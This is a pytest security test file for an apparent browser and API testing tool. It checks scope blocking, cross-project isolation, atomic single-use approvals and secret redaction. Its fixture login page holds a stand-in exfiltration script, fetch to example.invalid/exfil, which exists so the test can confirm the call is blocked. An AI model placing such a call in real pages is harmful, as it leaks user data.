"""Security hardening & persistent live browser session tests (SRS v2.0 RC Priorities 1 & 4).

Verifies:
- Concurrent single-use approval consumption is strictly atomic (5 threads -> exactly 1 succeeds)
- Persistent live browser session: launch -> navigate -> capture -> scan -> field-check -> stop
- Subresource & redirect blocking inside persistent session
- Cross-project 404 isolation on live session endpoints
- Secret redaction across API responses, DB bytes, and exported CSV
"""

from __future__ import annotations

import concurrent.futures
import socket
import threading
import time
from collections.abc import Generator
from pathlib import Path

import httpx
import pytest
import uvicorn
from alembic import command
from alembic.config import Config
from app.config import Settings
from app.db.session import get_engine, init_db
from app.main import create_app
from fastapi import FastAPI, Request
from fastapi.responses import HTMLResponse, JSONResponse, RedirectResponse
from fastapi.testclient import TestClient


def _free_port() -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.bind(("127.0.0.1", 0))
        return int(s.getsockname()[1])


@pytest.fixture(scope="module")
def sec_fixture_url() -> Generator[str, None, None]:
    port = _free_port()
    fx = FastAPI()

    @fx.get("/healthz")
    def hz() -> dict[str, str]:
        return {"status": "ok"}

    @fx.get("/login-sim", response_class=HTMLResponse)
    def login_sim() -> HTMLResponse:
        return HTMLResponse(
            """<!doctype html><html><body>
            <h1>Login</h1>
            <img src="https://example.invalid/tracker.png" alt="blocked subresource" />
            <form><label for="u">User</label><input id="u" type="text" required maxlength="20"/></form>
            <script>fetch("https://example.invalid/exfil").catch(()=>{});</script>
            <a href="/after-login">Go Dashboard</a>
            </body></html>"""
        )

    @fx.get("/after-login", response_class=HTMLResponse)
    def after_login() -> HTMLResponse:
        return HTMLResponse(
            """<!doctype html><html><body>
            <h1>Dashboard@@</h1>
            <p>Authenticated view preserved.</p>
            <input type="text" name="unlabeled_field" />
            </body></html>"""
        )

    @fx.get("/redir-ext")
    def redir_ext() -> RedirectResponse:
        return RedirectResponse("https://example.invalid/escape", status_code=302)

    @fx.get("/api/protected")
    def api_prot(request: Request) -> JSONResponse:
        if "Bearer " not in request.headers.get("authorization", ""):
            return JSONResponse({"error": "unauth"}, status_code=401)
        return JSONResponse({"ok": True}, status_code=200)

    srv = uvicorn.Server(uvicorn.Config(fx, host="127.0.0.1", port=port, log_level="warning"))
    th = threading.Thread(target=srv.run, daemon=True)
    th.start()
    url = f"http://127.0.0.1:{port}"
    for _ in range(40):
        try:
            if httpx.get(f"{url}/healthz", timeout=1, trust_env=False).status_code == 200:
                break
        except Exception:
            time.sleep(0.1)
    yield url
    srv.should_exit = True
    th.join(timeout=5)


@pytest.mark.integration
def test_persistent_live_session_and_subresource_isolation(
    tmp_path: Path, sec_fixture_url: str
) -> None:
    data_dir = tmp_path / "live_sec"
    data_dir.mkdir(parents=True, exist_ok=True)
    db_path = data_dir / "testpilot.db"
    settings = Settings(
        data_dir=data_dir,
        db_url=f"sqlite:///{db_path.as_posix()}",
        ai_provider="disabled",
        enable_browser=True,
        enable_ui_checks=True,
        memory_safeguards_enabled=False,
        app_token="sec-test-token-12345678",
    )
    cfg = Config("alembic.ini")
    cfg.set_main_option("sqlalchemy.url", settings.resolved_db_url)
    command.upgrade(cfg, "head")
    init_db(settings)
    hdr = {"Authorization": f"Bearer {settings.get_or_create_token()}"}

    try:
        with TestClient(create_app(settings)) as client:
            pid = client.post(
                "/api/v1/projects",
                headers=hdr,
                json={"name": "Live", "key": "LIVE", "scope_acknowledged": True},
            ).json()["data"]["id"]
            other = client.post(
                "/api/v1/projects",
                headers=hdr,
                json={"name": "Other", "key": "OTHR", "scope_acknowledged": True},
            ).json()["data"]["id"]
            env_id = client.post(
                f"/api/v1/projects/{pid}/environments",
                headers=hdr,
                json={
                    "name": "Local",
                    "kind": "local",
                    "base_url": sec_fixture_url,
                    "allow_mutations": False,
                    "authorization_note": "Security test",
                },
            ).json()["data"]["id"]

            # Launch persistent session
            sess = client.post(
                f"/api/v1/projects/{pid}/browser/sessions",
                headers=hdr,
                json={
                    "environment_id": env_id,
                    "scope_confirmed": True,
                    "launch_live": True,
                    "headless": True,
                    "start_url": f"{sec_fixture_url}/login-sim",
                },
            ).json()["data"]
            sid = sess["id"]

            # Status + cross-project denial
            st = client.get(
                f"/api/v1/projects/{pid}/browser/sessions/{sid}/status", headers=hdr
            ).json()["data"]
            assert st["live"] is True
            assert (
                client.get(
                    f"/api/v1/projects/{other}/browser/sessions/{sid}/status", headers=hdr
                ).status_code
                == 404
            )

            # Capture current page -> external img/fetch subresources MUST be blocked
            cap = client.post(
                f"/api/v1/projects/{pid}/browser/sessions/{sid}/capture-current", headers=hdr
            ).json()["data"]
            assert any(e["kind"] == "scope_blocked" for e in cap["events"])

            # Non-submitting field check on live page WITHOUT reloading
            fc = client.post(
                f"/api/v1/projects/{pid}/browser/sessions/{sid}/field-check",
                headers=hdr,
                json={
                    "field_selector": "#u",
                    "field_name": "user",
                    "input_type": "text",
                    "required": True,
                    "max_length": 20,
                },
            ).json()["data"]
            assert fc["counts"]["fail"] == 0

            # Navigate to out-of-scope redirect MUST be denied
            bad_nav = client.post(
                f"/api/v1/projects/{pid}/browser/sessions/{sid}/navigate",
                headers=hdr,
                json={"url": "https://example.invalid/escape"},
            )
            assert bad_nav.status_code == 400

            # Navigate in-scope & run text/UI scan on live page
            nav = client.post(
                f"/api/v1/projects/{pid}/browser/sessions/{sid}/navigate",
                headers=hdr,
                json={"url": f"{sec_fixture_url}/after-login"},
            ).json()["data"]
            assert "/after-login" in nav["route"]
            scan = client.post(
                f"/api/v1/projects/{pid}/browser/sessions/{sid}/scan-current", headers=hdr
            ).json()["data"]
            assert scan["text_findings_count"] >= 1
            assert scan["layout_findings_count"] >= 1

            # Explicit stop releases session cleanly
            client.post(f"/api/v1/projects/{pid}/browser/sessions/{sid}/stop", headers=hdr)
            st_after = client.get(
                f"/api/v1/projects/{pid}/browser/sessions/{sid}/status", headers=hdr
            ).json()["data"]
            assert st_after["live"] is False
    finally:
        get_engine().dispose()


@pytest.mark.integration
def test_atomic_single_use_api_approval_under_concurrency(
    tmp_path: Path, sec_fixture_url: str
) -> None:
    data_dir = tmp_path / "conc_sec"
    data_dir.mkdir(parents=True, exist_ok=True)
    db_path = data_dir / "testpilot.db"
    settings = Settings(
        data_dir=data_dir,
        db_url=f"sqlite:///{db_path.as_posix()}",
        ai_provider="disabled",
        enable_api_lab=True,
        app_token="conc-test-token-12345678",
    )
    cfg = Config("alembic.ini")
    cfg.set_main_option("sqlalchemy.url", settings.resolved_db_url)
    command.upgrade(cfg, "head")
    init_db(settings)
    hdr = {"Authorization": f"Bearer {settings.get_or_create_token()}"}

    secret_val = "CONCURRENCY_SECRET_TOKEN_XYZ_777"
    try:
        with TestClient(create_app(settings)) as client:
            pid = client.post(
                "/api/v1/projects",
                headers=hdr,
                json={"name": "Conc", "key": "CONC", "scope_acknowledged": True},
            ).json()["data"]["id"]
            env_id = client.post(
                f"/api/v1/projects/{pid}/environments",
                headers=hdr,
                json={
                    "name": "Local",
                    "kind": "local",
                    "base_url": sec_fixture_url,
                    "allow_mutations": False,
                    "authorization_note": "Concurrency test",
                },
            ).json()["data"]["id"]
            req = client.post(
                f"/api/v1/projects/{pid}/api-requests",
                headers=hdr,
                json={
                    "name": "Protected",
                    "method": "GET",
                    "path": "/api/protected",
                    "secret_refs": ["auth_bearer"],
                    "assertions": [{"operator": "status_eq", "expected": 200}],
                },
            ).json()["data"]
            app_id = client.post(
                f"/api/v1/projects/{pid}/api-requests/{req['id']}/approve",
                headers=hdr,
                json={"environment_id": env_id},
            ).json()["data"]["approval_id"]

            def _fire(_: int) -> int:
                r = client.post(
                    f"/api/v1/projects/{pid}/api-requests/{req['id']}/run",
                    headers=hdr,
                    json={"approval_id": app_id, "secrets": {"auth_bearer": secret_val}},
                )
                return r.status_code

            with concurrent.futures.ThreadPoolExecutor(max_workers=5) as ex:
                codes = list(ex.map(_fire, range(5)))

            assert codes.count(200) == 1, f"Expected EXACTLY 1 atomic success, got {codes}"
            assert codes.count(400) == 4, f"Expected 4 replay denials, got {codes}"
            assert secret_val not in db_path.read_bytes().decode("utf-8", errors="ignore")
    finally:
        get_engine().dispose()
